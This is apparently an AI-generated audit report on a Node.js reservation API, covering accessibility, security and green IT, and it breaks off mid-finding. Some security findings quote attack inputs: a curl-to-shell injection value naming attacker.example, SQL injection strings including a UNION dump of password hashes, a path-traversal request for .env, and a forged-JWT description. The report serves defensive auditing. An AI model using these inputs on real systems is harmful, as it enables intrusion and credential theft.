# Audit report — audit-02-api-node

> Automatic audit on three axes: accessibility, security, green IT.  
> Audited repository: `audit-02-api-node` (commit `1f7f724`) — 19 files.  
> Generated on 2026-12-04 at 10:43 UTC by `claude-haiku-5-5` agents, each finding having been reviewed by a verifier agent.

## Summary

| Axis | 🔴 Critical | 🟠 Major | 🟡 Minor | Total |
|---|---:|---:|---:|---:|
| Accessibility | 0 | 5 | 2 | **7** |
| Security | 11 | 19 | 12 | **42** |
| Green IT | 0 | 7 | 12 | **19** |
| **Total** | **11** | **31** | **26** | **68** |

The repository is in a critical state on security: 11 of its 42 security findings are critical, covering committed production secrets, an authentication bypass that skips JWT signature checks, SQL injection in two routes, OS command injection, and remote code execution through the cookie deserializer. The remaining security findings are mostly major, including vulnerable dependencies, unsalted MD5 password hashing, and missing rate limiting on login. Accessibility has 7 findings (5 major, 2 minor), all in the confirmation email template and fixable within that single file. Green IT has 19 findings (7 major), concentrated in the reminder job that scans the whole reservations table every 10 seconds, the unbounded export and room listing routes, and a Docker image that ships development tooling.

**Where to start:**

1. Remove the .env file from the repository and the Docker image, rotate the exposed JWT secret and SMTP password, and delete the hardcoded fallback credentials (SEC-01, SEC-12, SEC-10).
2. Verify JWT signatures and expiration in the authentication middleware, and refuse to start without JWT_SECRET (SEC-03, SEC-20, SEC-23).
3. Remove node-serialize from the preferences cookie handling and drop the package, since it is an unpatched code execution path (SEC-11, SEC-02).
4. Replace the string-concatenated SQL in the login route and the salle search with parameterized queries (SEC-04, SEC-08).
5. Remove the shell exec and the unchecked nom parameter from the export route, and stop serving the exports folder publicly (SEC-05, SEC-06, SEC-25, SEC-09).
6. Add ownership checks and an allow-list of updatable fields to the reservation routes (SEC-07, SEC-26, SEC-27).

**List of findings:**

| Id | Severity | Finding | Location |
|---|---|---|---|
| A11Y-01 | 🟠 Major | Missing lang attribute on html element of confirmation email | `src/templates/confirmation.html:2` |
| A11Y-02 | 🟠 Major | Logo image without alt attribute in confirmation email | `src/templates/confirmation.html:10` |
| A11Y-03 | 🟠 Major | Reservation status conveyed only by an orange colour swatch | `src/templates/confirmation.html:18` |
| A11Y-04 | 🟠 Major | Non-descriptive link text "cliquez ici" in confirmation email | `src/templates/confirmation.html:21` |
| A11Y-05 | 🟠 Major | Footer text contrast 1.92:1 (#bbbbbb on #ffffff) | `src/templates/confirmation.html:25` |
| A11Y-06 | 🟡 Minor | Missing title element in confirmation email | `src/templates/confirmation.html:3` |
| A11Y-07 | 🟡 Minor | Reservation number not marked up as a heading | `src/templates/confirmation.html:15` |
| SEC-01 | 🔴 Critical | Production secrets committed in .env (JWT secret and SMTP password), not excluded by .gitignore | `.env:3` |
| SEC-02 | 🔴 Critical | node-serialize 0.0.4 is abandoned and has an unpatched code execution advisory | `package.json:20` |
| SEC-03 | 🔴 Critical | Authentication bypass: JWT is decoded but its signature is never verified | `src/middleware/authentification.js:8` |
| SEC-04 | 🔴 Critical | SQL injection in the login query built by string concatenation | `src/routes/auth.js:29` |
| SEC-05 | 🔴 Critical | OS command injection in the export archive route | `src/routes/export.js:24` |
| SEC-06 | 🔴 Critical | Path traversal allows reading arbitrary server files via export download | `src/routes/export.js:32` |
| SEC-07 | 🔴 Critical | Any authenticated user can modify any reservation, including status, price and owner (mass assignment) | `src/routes/reservations.js:40` |
| SEC-08 | 🔴 Critical | SQL injection in the public salle search endpoint | `src/routes/salles.js:25` |
| SEC-09 | 🔴 Critical | Export directory published without authentication, with directory listing | `src/server.js:28` |
| SEC-10 | 🔴 Critical | Hardcoded fallback SMTP password in source code | `src/utils/mail.js:10` |
| SEC-11 | 🔴 Critical | Cookie deserialization with node-serialize allows remote code execution | `src/utils/preferences.js:8` |
| SEC-12 | 🟠 Major | Docker image copies the .env file with the production secrets | `Dockerfile:4` |
| SEC-13 | 🟠 Major | body-parser 1.18.2 has high-severity denial-of-service advisories | `package.json:12` |
| SEC-14 | 🟠 Major | express 4.16.0 has high-severity advisories (open redirect, XSS in redirect, vulnerable body-parser) | `package.json:15` |
| SEC-15 | 🟠 Major | lodash 4.17.11 has critical known vulnerabilities (command injection, prototype pollution) | `package.json:17` |
| SEC-16 | 🟠 Major | moment 2.24.0 has high-severity path traversal and ReDoS advisories | `package.json:18` |
| SEC-17 | 🟠 Major | nodemailer 6.4.2 has critical header and command injection advisories | `package.json:21` |
| SEC-18 | 🟠 Major | request 2.88.0 is deprecated, has critical SSRF advisories and is not used | `package.json:23` |
| SEC-19 | 🟠 Major | sqlite3 4.0.6 has high-severity advisories (vulnerable node-pre-gyp and request) | `package.json:25` |
| SEC-20 | 🟠 Major | Hardcoded fallback JWT signing secret | `src/routes/auth.js:8` |
| SEC-21 | 🟠 Major | Passwords hashed with unsalted MD5 | `src/routes/auth.js:11` |
| SEC-22 | 🟠 Major | No limit on login attempts (no brute-force protection) | `src/routes/auth.js:27` |
| SEC-23 | 🟠 Major | JWT issued without expiration | `src/routes/auth.js:38` |
| SEC-24 | 🟠 Major | Login response returns the full user row, including the password hash | `src/routes/auth.js:39` |
| SEC-25 | 🟠 Major | Path traversal allows writing CSV files outside the export directory | `src/routes/export.js:23` |
| SEC-26 | 🟠 Major | Reservation detail readable by any authenticated user (IDOR) | `src/routes/reservations.js:12` |
| SEC-27 | 🟠 Major | Any authenticated user can delete any reservation (no ownership check) | `src/routes/reservations.js:53` |
| SEC-28 | 🟠 Major | Unauthenticated listing of every salle with all reservations and their owners | `src/routes/salles.js:14` |
| SEC-29 | 🟠 Major | Error handler returns stack traces and internal messages to the client | `src/server.js:41` |
| SEC-30 | 🟠 Major | Plaintext password written to the application logs at registration | `src/utils/mail.js:20` |
| SEC-31 | 🟡 Minor | No lockfile: dependency versions are not pinned in the repository | repository |
| SEC-32 | 🟡 Minor | Unpinned base image (node:latest) | `Dockerfile:1` |
| SEC-33 | 🟡 Minor | Container runs as root with the nodemon development server | `Dockerfile:8` |
| SEC-34 | 🟡 Minor | cookie-parser 1.4.3 has a low-severity advisory via the cookie package | `package.json:13` |
| SEC-35 | 🟡 Minor | jsonwebtoken 8.5.0 has high-severity advisories (algorithm confusion, insecure default verify) | `package.json:16` |
| SEC-36 | 🟡 Minor | nodemon 2.0.2 (development tool) is in production dependencies with a moderate advisory | `package.json:22` |
| SEC-37 | 🟡 Minor | Login error messages reveal whether an e-mail account exists | `src/routes/auth.js:34` |
| SEC-38 | 🟡 Minor | Reservation duration check bypassed by reversed or invalid dates | `src/routes/reservations.js:22` |
| SEC-39 | 🟡 Minor | No security headers middleware (helmet) on the Express application | `src/server.js:19` |
| SEC-40 | 🟡 Minor | CORS allows every origin with credentials | `src/server.js:21` |
| SEC-41 | 🟡 Minor | JSON and form bodies accepted up to 50 MB | `src/server.js:23` |
| SEC-42 | 🟡 Minor | SMTP connection does not require TLS | `src/utils/mail.js:7` |
| GREEN-01 | 🟠 Major | Reminder job loads the whole reservations table on every run | `src/jobs/rappels.js:7` |
| GREEN-02 | 🟠 Major | N+1 queries and per-row writes in the reminder job | `src/jobs/rappels.js:10` |
| GREEN-03 | 🟠 Major | Reminder job polls every 10 seconds | `src/jobs/rappels.js:23` |
| GREEN-04 | 🟠 Major | Archive export loads the whole reservations table into memory | `src/routes/export.js:16` |
| GREEN-05 | 🟠 Major | Export download reads the whole file synchronously into memory | `src/routes/export.js:33` |
| GREEN-06 | 🟠 Major | N+1 queries and unbounded load in GET /api/salles | `src/routes/salles.js:14` |
| GREEN-07 | 🟠 Major | No response compression middleware on the API | `src/server.js:19` |
| GREEN-08 | 🟡 Minor | Generated export files not excluded from version control | `.gitignore:2` |
| GREEN-09 | 🟡 Minor | No lockfile: dependency tree not reproducible and not cacheable | repository |
| GREEN-10 | 🟡 Minor | Unpinned full base image node:latest, single stage | `Dockerfile:1` |
| GREEN-11 | 🟡 Minor | COPY . . before npm install: cache invalidated and host artefacts copied into the image | `Dockerfile:4` |
| GREEN-12 | 🟡 Minor | Production container runs nodemon (file watcher) instead of node | `Dockerfile:8` |
| GREEN-13 | 🟡 Minor | lodash (full library) used for a single function call | `package.json:17` |
| GREEN-14 | 🟡 Minor | Development tool nodemon declared as a production dependency | `package.json:22` |
| GREEN-15 | 🟡 Minor | Declared dependency "request" is never imported | `package.json:23` |
| GREEN-16 | 🟡 Minor | Missing index on reservations.salle_id (and debut) | `src/db.js:27` |
| GREEN-17 | 🟡 Minor | CSV built by repeated string concatenation | `src/routes/export.js:21` |
| GREEN-18 | 🟡 Minor | Generated exports accumulate indefinitely and are written synchronously | `src/routes/export.js:23` |
| GREEN-19 | 🟡 Minor | Confirmation e-mail template read from disk on every send | `src/utils/mail.js:26` |

## Accessibility — 7 findings

### A11Y-01 · 🟠 Major · Missing lang attribute on html element of confirmation email

- **Where:** `src/templates/confirmation.html:2`
- **Rule:** RGAA 8.3; WCAG 3.1.1
- **Finding:** The <html> element has no lang attribute, although all the content is in French. Screen readers cannot select the French voice and pronunciation rules, so the text may be read with the wrong language engine.
- **Extract:**

  ```
  <html>
  ```
- **Fix:** Declare the language on the root element: <html lang="fr">
- **Verification:** confirmed by review — Line 2 is a bare <html> tag with no lang attribute, while all content is French. This is a Level A failure (WCAG 3.1.1) that affects screen reader language selection.

### A11Y-02 · 🟠 Major · Logo image without alt attribute in confirmation email

- **Where:** `src/templates/confirmation.html:10`
- **Rule:** RGAA 1.1; WCAG 1.1.1
- **Finding:** The Mairie logo <img> has no alt attribute, so screen readers fall back on the file name or the URL and announce the organisation's identity poorly. The template is sent by src/utils/mail.js (confirmation()) for every new reservation. Mail clients that block remote images also show nothing in its place.
- **Extract:**

  ```
  <img src="https://reservsalles.villebrune.example/img/logo-mairie.png" width="180">
  ```
- **Fix:** Add a meaningful alt text naming the organisation, for example: <img src="https://reservsalles.villebrune.example/img/logo-mairie.png" width="180" alt="Mairie de Villebrune">
- **Verification:** confirmed by review — Line 10 is an <img> with src and width but no alt attribute. mail.js line 27-29 sends this template unchanged as the HTML part for every confirmation, so the defect reaches users.

### A11Y-03 · 🟠 Major · Reservation status conveyed only by an orange colour swatch

- **Where:** `src/templates/confirmation.html:18`
- **Rule:** RGAA 3.1; WCAG 1.4.1
- **Finding:** The status of the request is shown by an orange 12px square (background #f39c12) next to the label "Statut de la demande", but the HTML never states the status in text. Users who cannot perceive colour, or whose mail client drops inline styles, cannot tell whether the request is pending. The text-only sentence in mail.js (line 29) says "en attente de validation", but the HTML version does not.
- **Extract:**

  ```
  <span style="display:inline-block;width:12px;height:12px;background:#f39c12;"></span>
  ```
- **Fix:** Write the status as text and keep the swatch decorative: <span aria-hidden="true" style="display:inline-block;width:12px;height:12px;background:#f39c12;"></span> En attente de validation
- **Verification:** confirmed by review — Line 18 is an empty coloured span; the "Statut de la demande" label at line 19 has no status word after it, so the pending status is conveyed only by colour in the HTML. The "en attente" wording exists only in the plain-text part in mail.js line 29.

### A11Y-04 · 🟠 Major · Non-descriptive link text "cliquez ici" in confirmation email

- **Where:** `src/templates/confirmation.html:21`
- **Rule:** RGAA 6.1; WCAG 2.4.4
- **Finding:** The only action link of the email reads "cliquez ici", which means nothing out of context. Screen reader users navigating by links hear a list of identical, unexplained links, and cannot tell that this link is the way to track or cancel the reservation.
- **Extract:**

  ```
  <p>Pour suivre ou annuler votre demande, <a href="https://reservsalles.villebrune.example/mes-reservations">cliquez ici</a>.</p>
  ```
- **Fix:** Make the link text describe its destination: <a href="https://reservsalles.villebrune.example/mes-reservations">Suivre ou annuler ma réservation</a>, and drop the surrounding "Pour suivre ou annuler votre demande," sentence fragment if it becomes redundant.
- **Verification:** confirmed by review — Line 21 has the link text "cliquez ici" as the sole call-to-action; the surrounding sentence gives some context, but the link text alone is non-descriptive and is the only action link in the email. Kept at major as a partial-impact link-purpose failure.

### A11Y-05 · 🟠 Major · Footer text contrast 1.92:1 (#bbbbbb on #ffffff)

- **Where:** `src/templates/confirmation.html:25`
- **Rule:** RGAA 3.2; WCAG 1.4.3
- **Finding:** The footer text "Mairie de Villebrune · Services techniques · Ne pas répondre à ce message." is set in #bbbbbb at 10px. The cell has no background of its own and inherits the white #ffffff background of the enclosing table (line 7), giving a computed contrast ratio of about 1.92:1 (L(#bbbbbb) ≈ 0.498, L(#ffffff) = 1). This is well below the 4.5:1 minimum for small text, and the pre-scan did not check this pair.
- **Extract:**

  ```
  <td style="padding:16px 24px;color:#bbbbbb;font-size:10px;">
  ```
- **Fix:** Use a darker grey that reaches at least 4.5:1 on white, for example color:#595959 (about 7:1), keeping the font size at 12px or more: <td style="padding:16px 24px;color:#595959;font-size:12px;">
- **Verification:** confirmed by review — The footer cell at line 25 sets color:#bbbbbb at 10px with no own background, sitting on the white table background from line 7. I recomputed L(#bbbbbb) ≈ 0.497, giving a contrast of about 1.92:1, far below the 4.5:1 minimum for small text.

### A11Y-06 · 🟡 Minor · Missing title element in confirmation email

- **Where:** `src/templates/confirmation.html:3`
- **Rule:** RGAA 8.5; WCAG 2.4.2
- **Finding:** The document <head> contains only a charset meta and no <title>. Clients that expose a document title (for example when the HTML is opened in a browser tab or a reader view) have no descriptive name for this message. The subject line in mail.js is not part of the HTML document.
- **Extract:**

  ```
  <head>
  ```
- **Fix:** Add a specific title inside <head>: <title>Réservation n°{{numero}} enregistrée - ReservSalles</title>
- **Verification:** confirmed by review — The <head> at lines 3-5 contains only a charset meta and no <title> element. The impact is limited to clients that display a document title, which fits minor.

### A11Y-07 · 🟡 Minor · Reservation number not marked up as a heading

- **Where:** `src/templates/confirmation.html:15`
- **Rule:** RGAA 9.1; WCAG 1.3.1
- **Finding:** The main title of the message ("Réservation n°…") is a styled <p> with no heading element. The template has no heading at all (0 h1 in the pre-scan), so screen reader users navigating by headings cannot find the subject of the message.
- **Extract:**

  ```
  <p style="font-size:20px;font-weight:bold;">Réservation n°{{numero}}</p>
  ```
- **Fix:** Use a real heading for the title: <h1 style="font-size:20px;font-weight:bold;margin:0 0 12px;">Réservation n°{{numero}}</h1>
- **Verification:** confirmed by review — Line 15 is a styled <p> with inline font-size and bold for "Réservation n°{{numero}}", and the file contains no heading element at all. This is a structural markup gap with cosmetic-to-moderate impact, so minor.

## Security — 42 findings

### SEC-01 · 🔴 Critical · Production secrets committed in .env (JWT secret and SMTP password), not excluded by .gitignore

- **Where:** `.env:3`
- **Rule:** OWASP A02:2021 – Cryptographic Failures; OWASP A07:2021 – Identification and Authentication Failures
- **Finding:** The real .env file (JWT secret on line 3, SMTP password on line 6 of the same file) is part of the repository, and .gitignore only lists node_modules/ and data/. gitleaks reported nothing, so the secrets are not detected by the scan. Anyone with read access to the repository (or to the Docker image, see the Dockerfile finding) can sign valid JWTs and log in to the municipality's SMTP account.
- **Extract:**

  ```
  JWT_SECRET=vB9************
  ```
- **Fix:** Remove the file from the index and ignore it: add `.env` to .gitignore, run `git rm --cached .env`, then rotate the JWT secret and the SMTP password (both are already exposed in history). Keep only .env.example in the repository, with placeholder values.
- **Verification:** confirmed by review — The .env file contains a non-placeholder JWT_SECRET on line 3 and a real-looking SMTP_PASSWORD on line 6, and .gitignore only lists node_modules/ and data/, so .env is not excluded. The same SMTP password is also hardcoded as a fallback in src/utils/mail.js, and .env.example shows placeholders, which confirms .env is meant to be local. I could not verify git tracking (no .git directory in the snapshot), but the file is present and not ignored, so the leak of secrets is real.

### SEC-02 · 🔴 Critical · node-serialize 0.0.4 is abandoned and has an unpatched code execution advisory

- **Where:** `package.json:20`
- **Rule:** OWASP A06:2021 – Vulnerable and Outdated Components; OWASP A08:2021 – Software and Data Integrity Failures
- **Finding:** npm audit reports a critical Code Execution advisory for node-serialize, with no fix published. The package is no longer maintained, and it is the code path of the cookie RCE finding in preferences.js line 8.
- **Extract:**

  ```
  "node-serialize": "0.0.4",
  ```
- **Fix:** Remove the dependency: `npm uninstall node-serialize`, and replace the cookie parsing with JSON.parse as described in the preferences.js finding.
- **Verification:** confirmed by review — src/utils/preferences.js line 8 calls serialize.unserialize on a base64 "prefs" cookie taken directly from the client, and lire is applied globally at server.js line 26 with no signature check. The package is the node-serialize 0.0.4 known to allow code execution through unserialize, so critical is justified.

### SEC-03 · 🔴 Critical · Authentication bypass: JWT is decoded but its signature is never verified

- **Where:** `src/middleware/authentification.js:8`
- **Rule:** OWASP A07:2021 – Identification and Authentication Failures; OWASP JWT Cheat Sheet (verify signature)
- **Finding:** jwt.decode only parses the token and does not check its signature or its expiration. Anyone can send `Authorization: Bearer` with a self-made payload such as {"id":1,"role":"admin"} and no valid signature. This gives access to every route protected by authentifier and exigerAdmin: the export archive and file download, and reservation read, modification and deletion for any user.
- **Extract:**

  ```
  const charge = jwt.decode(jeton);
  ```
- **Fix:** Use jwt.verify with an explicit algorithm and the server secret:
  const charge = jwt.verify(jeton, process.env.JWT_SECRET, { algorithms: ["HS256"] });
  and wrap it in try/catch to return 401 on failure, as the middleware already does for a missing token.
- **Verification:** confirmed by review — Line 8 calls jwt.decode, which does not verify the signature, and no jwt.verify exists anywhere in the repository. authentifier and exigerAdmin are mounted via router.use in src/routes/reservations.js and src/routes/export.js, which are loaded by src/server.js, so a forged token with role "admin" grants access to protected routes.

### SEC-04 · 🔴 Critical · SQL injection in the login query built by string concatenation

- **Where:** `src/routes/auth.js:29`
- **Rule:** OWASP A03:2021 – Injection
- **Finding:** The e-mail sent by the client goes straight into the SQL text. An attacker can send email = "admin@x' OR '1'='1' --" to log in as the first user (often an admin) without knowing the password. The attacker can also read other tables with UNION. The unauthenticated route is public.
- **Extract:**

  ```
  const sql = "SELECT * FROM utilisateurs WHERE email = '" + email + "' AND mot_de_passe = '" + hacher(motDePasse) + "'";
  ```
- **Fix:** Use a parameterised query, as already done on line 33 of the same file:
  db.get("SELECT * FROM utilisateurs WHERE email = ? AND mot_de_passe = ?", [email, hacher(motDePasse)], function (err, utilisateur) { ... });
- **Verification:** confirmed by review — The login SQL on line 29 concatenates the raw email into the query text and runs it through db.get without parameters, while the route is unauthenticated and mounted at /api/auth in server.js. This is a direct SQL injection that can bypass authentication.

### SEC-05 · 🔴 Critical · OS command injection in the export archive route

- **Where:** `src/routes/export.js:24`
- **Rule:** OWASP A03:2021 – Injection (OS command injection)
- **Finding:** The query parameter `nom` (req.query.nom, line 15) is inserted into a shell command run with exec. A value such as `x;curl attacker.example|sh` runs arbitrary commands as the server user. The route is protected only by the forgeable JWT check described above, so in practice it is reachable without valid credentials.
- **Extract:**

  ```
  exec("cd " + DOSSIER + " && zip " + nom + ".zip " + nom + ".csv", function (err2) {
  ```
- **Fix:** Do not use a shell. Use execFile with an argument array and a whitelisted file name:
  if (!/^[A-Za-z0-9_-]{1,64}$/.test(nom)) return res.status(400).json({ erreur: "Nom invalide" });
  execFile("zip", [nom + ".zip", nom + ".csv"], { cwd: DOSSIER }, cb);
- **Verification:** confirmed by review — req.query.nom is concatenated unescaped into a shell string passed to exec (line 24). The router is gated by authentifier, which uses jwt.decode without signature verification (authentification.js line 8), so an attacker can forge a role "admin" token and reach the route.

### SEC-06 · 🔴 Critical · Path traversal allows reading arbitrary server files via export download

- **Where:** `src/routes/export.js:32`
- **Rule:** OWASP A01:2021 – Broken Access Control (path traversal); CWE-22
- **Finding:** req.query.nom is joined to the export directory without normalisation or checking, then read with readFileSync and returned in the response. A request such as GET /api/export/fichier?nom=../.env or ?nom=../src/db.js reads any file readable by the Node process, including the secrets in .env. path.join resolves the `..` segments, so the directory restriction does not apply.
- **Extract:**

  ```
  const fichier = path.join(DOSSIER, req.query.nom);
  ```
- **Fix:** Resolve the path and confirm it stays inside the export directory, and only serve regular files:
  const fichier = path.resolve(DOSSIER, path.basename(String(req.query.nom || "")));
  if (!fichier.startsWith(DOSSIER + path.sep)) return res.status(400).json({ erreur: "Nom invalide" });
  Use fs.promises.readFile in a try/catch that returns 404.
- **Verification:** confirmed by review — req.query.nom goes straight into path.join(DOSSIER, ...) and then into readFileSync and res.send (lines 32-34) with no normalisation or containment check. Reachable through the forgeable jwt.decode-only gate, so ../ sequences can read files outside exports/.

### SEC-07 · 🔴 Critical · Any authenticated user can modify any reservation, including status, price and owner (mass assignment)

- **Where:** `src/routes/reservations.js:40`
- **Rule:** OWASP A01:2021 – Broken Access Control (IDOR and mass assignment, OWASP API1:2023 and API6:2023)
- **Finding:** PUT /api/reservations/:id loads any reservation by id, without checking that req.utilisateur owns it, then merges the whole request body into it. A user can set statut to a validated value (bypassing the services techniques approval), set tarif to 0, or reassign utilisateur_id to another account. Every field of the update statement comes from this merged object.
- **Extract:**

  ```
  const maj = Object.assign(resa, req.body);
  ```
- **Fix:** Check ownership (or the admin role) and only accept whitelisted fields:
  if (resa.utilisateur_id !== req.utilisateur.id && req.utilisateur.role !== "admin") return res.status(403).json({ erreur: "Accès refusé" });
  const { debut, fin, motif } = req.body;  // only the fields the owner may change
  and keep statut, tarif and utilisateur_id under admin control only.
- **Verification:** confirmed by review — Line 40 merges the whole req.body into the loaded row with Object.assign, and lines 42-43 write statut, tarif and utilisateur_id from that merged object with no ownership check. The router only applies authentifier, which uses jwt.decode without verifying the signature (authentification.js line 8), so any caller can forge a token.

### SEC-08 · 🔴 Critical · SQL injection in the public salle search endpoint

- **Where:** `src/routes/salles.js:25`
- **Rule:** OWASP A03:2021 – Injection
- **Finding:** The query parameter q of GET /api/salles/recherche is concatenated into the SQL statement without authentication. A value such as `x%' UNION SELECT id,email,mot_de_passe,association,telephone,role FROM utilisateurs --` dumps the user table, including the MD5 password hashes. The error handler also returns the SQL error text.
- **Extract:**

  ```
  db.all("SELECT * FROM salles WHERE nom LIKE '%" + q + "%'", function (err, salles) {
  ```
- **Fix:** Bind the pattern as a parameter:
  db.all("SELECT * FROM salles WHERE nom LIKE ?", ["%" + q + "%"], function (err, salles) { ... });
- **Verification:** confirmed by review — The query parameter q is concatenated directly into the SQL string at line 25, and the route in server.js is mounted without any authentication middleware. The error handler in server.js (line 41) returns err.message and err.stack, so SQL errors leak; the passwords are MD5 (auth.js line 11). The example payload in the finding has 6 UNION columns while salles has 5, so it would error as written, but a 5-column UNION against utilisateurs remains a working injection.

### SEC-09 · 🔴 Critical · Export directory published without authentication, with directory listing

- **Where:** `src/server.js:28`
- **Rule:** OWASP A01:2021 – Broken Access Control; OWASP A05:2021 – Security Misconfiguration
- **Finding:** The exports folder, which holds every reservation CSV and ZIP generated by the admin archive route, is served statically to anyone, and serve-index lists its content. The admin check of /api/export is bypassed entirely, so any visitor can list and download all reservation exports (association ids, motifs, statuses, amounts).
- **Extract:**

  ```
  app.use("/exports", express.static(path.join(__dirname, "../exports")), serveIndex(path.join(__dirname, "../exports")));
  ```
- **Fix:** Remove the public mount. Keep the exports reachable only through the authenticated, admin-only /api/export/fichier route, and delete serveIndex from the dependencies:
  // remove line 28 entirely
- **Verification:** confirmed by review — Line 28 mounts /exports with express.static and serve-index with no authentication, and it points to the same directory (repo/exports) where src/routes/export.js writes the reservation CSV and ZIP files behind authentifier/exigerAdmin. Anyone can list and download those exports, so the admin check is bypassed.

### SEC-10 · 🔴 Critical · Hardcoded fallback SMTP password in source code

- **Where:** `src/utils/mail.js:10`
- **Rule:** OWASP A07:2021 – Identification and Authentication Failures; CWE-798 (hardcoded credentials)
- **Finding:** If SMTP_PASSWORD is not set, the module silently uses a real-looking password written in the source, and the same fallback pattern is used for the SMTP user on line 9. The credential is exposed to anyone with the code, and the service keeps working with it instead of failing at startup. gitleaks did not detect it.
- **Extract:**

  ```
  pass: process.env.SMTP_PASSWORD || "Mai************",
  ```
- **Fix:** Fail at startup when the variable is missing and drop the literal:
  const pass = process.env.SMTP_PASSWORD;
  if (!pass) throw new Error("SMTP_PASSWORD is required");
  then use `pass: pass,` in createTransport. Rotate the exposed password.
- **Verification:** confirmed by review — Line 10 contains the literal fallback "Mai************" as the SMTP password, used silently when SMTP_PASSWORD is unset, and the same value is also present in .env line 6. This is a real hardcoded credential in source, so the critical severity is justified.

### SEC-11 · 🔴 Critical · Cookie deserialization with node-serialize allows remote code execution

- **Where:** `src/utils/preferences.js:8`
- **Rule:** OWASP A08:2021 – Software and Data Integrity Failures (insecure deserialization); OWASP A03:2021 – Injection
- **Finding:** The middleware runs on every request (server.js line 26) and passes the base64-decoded `prefs` cookie, which is fully controlled by the client, to node-serialize.unserialize. A crafted payload with an IIFE in the serialized object executes arbitrary code on the server before any authentication. No signature or integrity check protects the cookie.
- **Extract:**

  ```
  req.preferences = serialize.unserialize(brut);
  ```
- **Fix:** Remove node-serialize. Store the preferences as plain JSON and validate them:
  const p = JSON.parse(brut); req.preferences = { langue: p.langue === "en" ? "en" : "fr", vue: p.vue === "semaine" ? "semaine" : "mois" };
  Or sign the cookie with cookie-parser's signed cookies and a server secret.
- **Verification:** confirmed by review — Line 8 calls serialize.unserialize on the base64-decoded, client-controlled `prefs` cookie with no signature or integrity check. src/server.js line 26 applies preferences.lire globally via app.use (after cookieParser on line 25), so every request reaches it before any auth; node-serialize 0.0.4 (package.json line 20) evaluates IIFE-marked functions, so this is pre-authentication remote code execution.

### SEC-12 · 🟠 Major · Docker image copies the .env file with the production secrets

- **Where:** `Dockerfile:4`
- **Rule:** OWASP A05:2021 – Security Misconfiguration; OWASP Docker Security Cheat Sheet (secrets in images)
- **Finding:** `COPY . .` takes everything in the build context, including the .env file (JWT secret and SMTP password), the .git folder and any local data/ database. There is no .dockerignore. Anyone who can pull the image reads these secrets with `docker run --rm <image> cat .env`.
- **Extract:**

  ```
  COPY . .
  ```
- **Fix:** Add a .dockerignore with at least `.env`, `.git`, `node_modules`, `data`, and inject the secrets at runtime with `docker run --env-file .env` or the orchestrator's secret store, not at build time.
- **Verification:** confirmed by review — The Dockerfile has `COPY . .` at line 4 and no .dockerignore exists in the repository listing, so the root .env (containing JWT_SECRET and SMTP_PASSWORD) is copied into the image. Exposure requires access to the image, so major is kept rather than critical.

### SEC-13 · 🟠 Major · body-parser 1.18.2 has high-severity denial-of-service advisories

- **Where:** `package.json:12`
- **Rule:** OWASP A06:2021 – Vulnerable and Outdated Components; CWE-400
- **Finding:** npm audit reports body-parser <=1.20.8 as vulnerable to denial of service through urlencoded parsing, invalid limit values that disable the size check, and trailing bytes after a compressed body. The parser runs on every request of the public API.
- **Extract:**

  ```
  "body-parser": "1.18.2",
  ```
- **Fix:** Update the pin: "body-parser": "1.20.4" or later, or simply let express 4.22.3 install its own body-parser by removing this direct dependency.
- **Verification:** confirmed by review — body-parser 1.18.2 is pinned at line 12 and applied to every request in server.js lines 23-24. The known urlencoded DoS advisories apply to this version, though the "invalid limit" vector does not, since the limit is hardcoded to 50mb; major is kept for the partial impact.

### SEC-14 · 🟠 Major · express 4.16.0 has high-severity advisories (open redirect, XSS in redirect, vulnerable body-parser)

- **Where:** `package.json:15`
- **Rule:** OWASP A06:2021 – Vulnerable and Outdated Components
- **Finding:** npm audit reports express <=4.21.2 as vulnerable to XSS via response.redirect(), open redirect in malformed URLs, and it pulls in vulnerable body-parser, cookie and qs versions. The application framework is the main attack surface of the API.
- **Extract:**

  ```
  "express": "4.16.0",
  ```
- **Fix:** Update the pin: "express": "4.22.3" (same major version, no API break).
- **Verification:** confirmed by review — express 4.16.0 is declared at line 15 and is the framework used by server.js and all routes. It is an old 4.x release that predates several published redirect and XSS fixes, so the major rating for a known-vulnerable framework stands.

### SEC-15 · 🟠 Major · lodash 4.17.11 has critical known vulnerabilities (command injection, prototype pollution)

- **Where:** `package.json:17`
- **Rule:** OWASP A06:2021 – Vulnerable and Outdated Components
- **Finding:** npm audit reports critical advisories for lodash <=4.17.23: command injection, prototype pollution, ReDoS and code injection via _.template. The version pinned here is affected. lodash is used in routes/salles.js for _.sortBy.
- **Extract:**

  ```
  "lodash": "4.17.11",
  ```
- **Fix:** Update the pin: "lodash": "4.18.1"
- **Verification:** confirmed by review (severity revised: 🔴 Critical → 🟠 Major) — lodash 4.17.11 is pinned at line 17 and is outdated, with known advisories. In src/routes/salles.js only _.sortBy(salles, "nom") with a fixed key is used, so the prototype pollution and template injection paths are not reached; severity is lowered from critical to major.

### SEC-16 · 🟠 Major · moment 2.24.0 has high-severity path traversal and ReDoS advisories

- **Where:** `package.json:18`
- **Rule:** OWASP A06:2021 – Vulnerable and Outdated Components; CWE-1333 (ReDoS)
- **Finding:** npm audit reports moment <=2.29.3 with a path traversal in moment.locale and an inefficient regular expression. moment parses the reservation dates from the request body (reservations.js line 20), so the ReDoS is reachable by any client.
- **Extract:**

  ```
  "moment": "2.24.0",
  ```
- **Fix:** Update the pin: "moment": "2.31.0" (or later), and validate the date strings before parsing them.
- **Verification:** confirmed by review — moment 2.24.0 is pinned at line 18 and reservations.js line 20-21 passes req.body.debut and req.body.fin directly to moment(), so the ReDoS-prone string parsing is reachable by any authenticated client. The path traversal part needs moment.locale with user input, which is not present, so major is kept for the reachable part.

### SEC-17 · 🟠 Major · nodemailer 6.4.2 has critical header and command injection advisories

- **Where:** `package.json:21`
- **Rule:** OWASP A06:2021 – Vulnerable and Outdated Components; OWASP A03:2021 – Injection
- **Finding:** npm audit reports critical advisories for nodemailer <=10.1.3: header injection, command injection, ReDoS and recipient-domain confusion. The e-mail addresses come from the registration form (auth.js line 15), so the injection surface is user-controlled.
- **Extract:**

  ```
  "nodemailer": "6.4.2",
  ```
- **Fix:** Update to a patched release, for example "nodemailer": "10.6.3" (major version change: review the createTransport options in mail.js), and validate the e-mail address format before sending.
- **Verification:** confirmed by review (severity revised: 🔴 Critical → 🟠 Major) — nodemailer 6.4.2 is pinned at line 21 and used in src/utils/mail.js, and the user-supplied email from the registration form reaches the sendMail "to" field (auth.js line 21). The vulnerable version is real, but the exact advisory severity cannot be checked in the repository, so the rating is lowered to major.

### SEC-18 · 🟠 Major · request 2.88.0 is deprecated, has critical SSRF advisories and is not used

- **Where:** `package.json:23`
